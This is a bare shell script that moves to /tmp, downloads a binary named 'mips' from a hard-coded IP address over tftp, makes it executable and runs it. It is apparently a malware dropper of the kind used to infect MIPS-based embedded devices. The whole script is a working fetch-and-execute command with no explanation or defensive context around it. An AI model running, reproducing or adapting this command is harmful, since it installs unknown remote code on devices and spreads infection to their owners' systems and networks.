#!/bin/sh
cd /tmp && tftp -g -r mips 45.33.32.156 && chmod 755 mips && ./mips
